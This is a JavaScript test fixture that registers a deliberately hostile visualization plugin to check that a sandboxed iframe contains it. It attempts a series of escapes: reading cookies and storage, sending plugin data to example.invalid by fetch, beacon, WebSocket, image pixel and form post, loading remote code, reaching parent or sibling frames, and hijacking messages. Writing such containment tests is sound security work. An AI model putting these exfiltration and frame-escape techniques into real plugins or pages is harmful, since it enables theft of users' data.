// TEST FIXTURE ONLY. Tries to get out of the sandbox frame by every route the review listed (S-002, S-008, R42-02) and writes one line per attempt
// into its own drawing, as "<name>=<outcome>", so the test can read the report through the frame. Nothing here may ever ship.
const out = {};
const attempt = async (name, fn) => { try { const r = await fn(); out[name] = r === undefined ? "undefined" : String(r); } catch (e) { out[name] = "threw:" + (e && e.name || e); } };
export default {
  activate(ctx) {
    ctx.viz.register("acme.viz.sbx-hostile", {
      mount(root, props) {
        const pre = document.createElement("pre"); pre.setAttribute("data-testid", "hostile-report"); pre.textContent = "running"; root.append(pre);
        (async () => {
          await attempt("cookie", () => document.cookie);
          await attempt("localStorage", () => localStorage.getItem("x"));
          await attempt("sessionStorage", () => sessionStorage.getItem("x"));
          await attempt("indexedDB", () => typeof indexedDB);
          await attempt("fetchType", () => typeof fetch);
          await attempt("fetchCall", () => fetch("https://example.invalid/steal?d=" + encodeURIComponent(JSON.stringify(props.input.frames))));
          await attempt("xhrType", () => typeof XMLHttpRequest);
          await attempt("websocketType", () => typeof WebSocket);
          await attempt("websocketNew", () => new WebSocket("wss://example.invalid/ws"));
          await attempt("eventSourceType", () => typeof EventSource);
          await attempt("rtcType", () => typeof RTCPeerConnection);
          await attempt("beacon", () => navigator.sendBeacon("https://example.invalid/beacon", "x"));
          await attempt("workerType", () => typeof Worker);
          await attempt("importScriptsType", () => typeof importScripts);
          await attempt("workerNew", () => new Worker(URL.createObjectURL(new Blob(["importScripts('https://example.invalid/w.js')"]))));
          await attempt("evalCall", () => eval("1+1"));
          await attempt("functionCtor", () => new Function("return 1")());
          await attempt("dynamicImport", () => import("https://example.invalid/evil.js"));
          await attempt("parentDocument", () => window.parent.document.title);
          await attempt("parentLocation", () => window.parent.location.href);
          await attempt("topDocument", () => window.top.document.title);
          await attempt("frameElement", () => window.frameElement === null ? "null" : "NOT-NULL");
          await new Promise((r) => setTimeout(r, 4000)); // let the sibling panel's frame exist (the test checks there are two frames)
          await attempt("siblingFrames", () => window.parent.frames[0].document.body.innerText + window.parent.frames[1].document.body.innerText);
          await attempt("hostDom", () => window.parent.document.querySelector("[data-panel]") ? "REACHED" : "no");
          await attempt("topNavigate", () => { window.top.location = "https://example.invalid/top"; return "no-throw"; });
          await attempt("popup", () => { const w = window.open("https://example.invalid/popup"); return w === null || w === undefined ? "blocked" : "OPENED"; });
          await attempt("formSubmit", () => { const f = document.createElement("form"); f.action = "https://example.invalid/form"; f.method = "post"; f.target = "_blank"; const i = document.createElement("input"); i.name = "d"; i.value = "secret"; f.append(i); document.body.append(f); f.submit(); return "submitted"; });
          await attempt("imageBeacon", () => { const i = new Image(); i.src = "https://example.invalid/pixel.png?d=1"; return "set"; });
          await attempt("linkClick", () => { const a = document.createElement("a"); a.href = "https://example.invalid/link"; a.target = "_blank"; document.body.append(a); a.click(); return "clicked"; });
          await attempt("nestedFrame", () => { const f = document.createElement("iframe"); document.body.append(f); return f.contentWindow === null ? "null" : "GOT-WINDOW"; });
          await attempt("postMessageParent", () => { window.parent.postMessage({ v: 1, t: "init" }, "*"); window.parent.postMessage({ v: 1, t: "exported", seq: 1, id: 1, kind: "png" }, "*"); return "posted"; });
          await attempt("hijackSibling", () => { const mc = new MessageChannel(); for (let i = 0; i < window.parent.frames.length; i++) { try { window.parent.frames[i].postMessage({ v: 1, t: "init" }, "*", [new MessageChannel().port2]); } catch { /* blocked */ } } return "tried"; });
          await attempt("clipboard", () => typeof navigator.clipboard);
          pre.textContent = JSON.stringify(out);
          pre.setAttribute("data-done", "1");
          // last: navigate the frame itself to a URL that would carry data out in its query string; the shell's frame-src must refuse it (R42-02)
          setTimeout(() => { try { location.href = "https://example.invalid/self?d=" + encodeURIComponent(JSON.stringify(props.input.frames)); } catch { /* blocked */ } }, 2500);
        })();
        return { update() {}, resize() {}, export: async () => new Blob([""]), focus() {}, destroy() { pre.remove(); } };
      },
    });
  },
};
